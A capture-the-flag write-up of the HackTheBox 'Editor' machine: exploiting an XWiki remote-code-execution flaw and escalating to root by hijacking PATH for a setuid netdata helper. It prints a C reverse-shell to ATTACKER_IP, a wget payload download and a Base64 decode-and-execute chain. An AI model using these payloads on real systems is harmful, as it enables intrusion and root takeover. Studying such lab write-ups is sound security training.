---
layout: post
title: "HTB - Editor"
date: 2026-12-29
categories: [HackTheBox, Linux]
tags: [htb, writeup, linux, xwiki, cve-2025-24893, rce, groovy, base64, privesc, sudo, netdata, ndsudo, PATH]
description: "Virtual-host fuzzing finds an internal XWiki instance; CVE-2025-24893 gives RCE as oliver; a setuid ndsudo wrapper with PATH hijacking escalates to root."
---

# Enumeration

Full TCP scan finds three services:

```
PORT     STATE SERVICE    VERSION
22/tcp   open  ssh
80/tcp   open  http
8080/tcp open  http-proxy
```

Port 80 serves a small page for `editor.htb`, while 8080 answers with an
empty default response. Host-header fuzzing against 8080 reveals a hidden
virtual host:

```bash
ffuf -c -w ~/tools/SecLists/Discovery/DNS/subdomains-top1million-110000.txt \
  -H "Host: FUZZ.editor.htb" -u http://10.129.150.123 -fw 4
```

```
wiki    [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 154ms]
```

`wiki.editor.htb` on 8080 redirects to an **XWiki Debian 15.10.8** instance.
That version is below 15.10.10, so it is affected by CVE-2025-24893.

---

# Foothold

## CVE-2025-24893 — XWiki RCE (reverse shell)

CVE-2025-24893 lets an attacker execute Groovy code through a URL parameter.
A reverse shell normally contains quotes that break the Groovy evaluation and
the URL, so the one-line shell command is Base64-encoded and delivered through
a decode-and-execute chain:

```
{echo,<base64>} | {base64,-d} | {bash,-i}
```

The target URL must **not** include a trailing slash or the `/xwiki` path —
the exploit appends it automatically.

```bash
# attacker
nc -lvnp 4444
# connect from 10.129.150.123
```

Shell lands as the wiki server's user:

```bash
whoami
oliver
```

Reading the flag from oliver's home directory:

```bash
cat /home/oliver/user.txt
# <user flag>
```

---

# Privilege Escalation

## setuid ndsudo — PATH Hijacking to Root

`oliver` belongs to a non-standard group: `netdata`. The netdata install ships
a setuid-root helper at `/opt/netdata/usr/libexec/netdata/plugins.d/ndsudo`,
which runs whitelisted disk commands **as root**:

```
$ /opt/netdata/usr/libexec/netdata/plugins.d/ndsudo --help
--test
 print the generated command that will be run, without running it.
--help
 print this message.
The following commands are supported:
- Command : nvme-list
 Executables: nvme
 Parameters : list --output-format=json
...
```

`ndsudo nvme-list` resolves the `nvme` executable through `$PATH`. Since the
wrapper runs as root and trusts the caller's PATH, planting a malicious
`nvme` earlier in the PATH gives root code execution:

```c
#include <unistd.h>
#include <stdlib.h>
int main() {
    setuid(0);
    system("bash -i >& /dev/tcp/ATTACKER_IP/4445 0>&1");
    return 0;
}
```

```bash
# attacker: serve the binary
gcc -o nvme exploit.c
python3 -m http.server 80

# on target, as oliver:
wget http://ATTACKER_IP/nvme
chmod +x nvme
export PATH=/tmp:$PATH
```

Listener on the attacker, then trigger the wrapper:

```bash
nc -lvnp 4445
/opt/netdata/usr/libexec/netdata/plugins.d/ndsudo nvme-list
```

Root shell:

```
id
uid=0(root) gid=0(root) groups=0(root)
cat /root/root.txt
61575596e580e20663f5c8aeeeacc97c
```

---

# References

- CVE-2025-24893: XWiki Remote Code Execution (affects <= 15.10.10)
- netdata `ndsudo` setuid wrapper, PATH-based executable resolution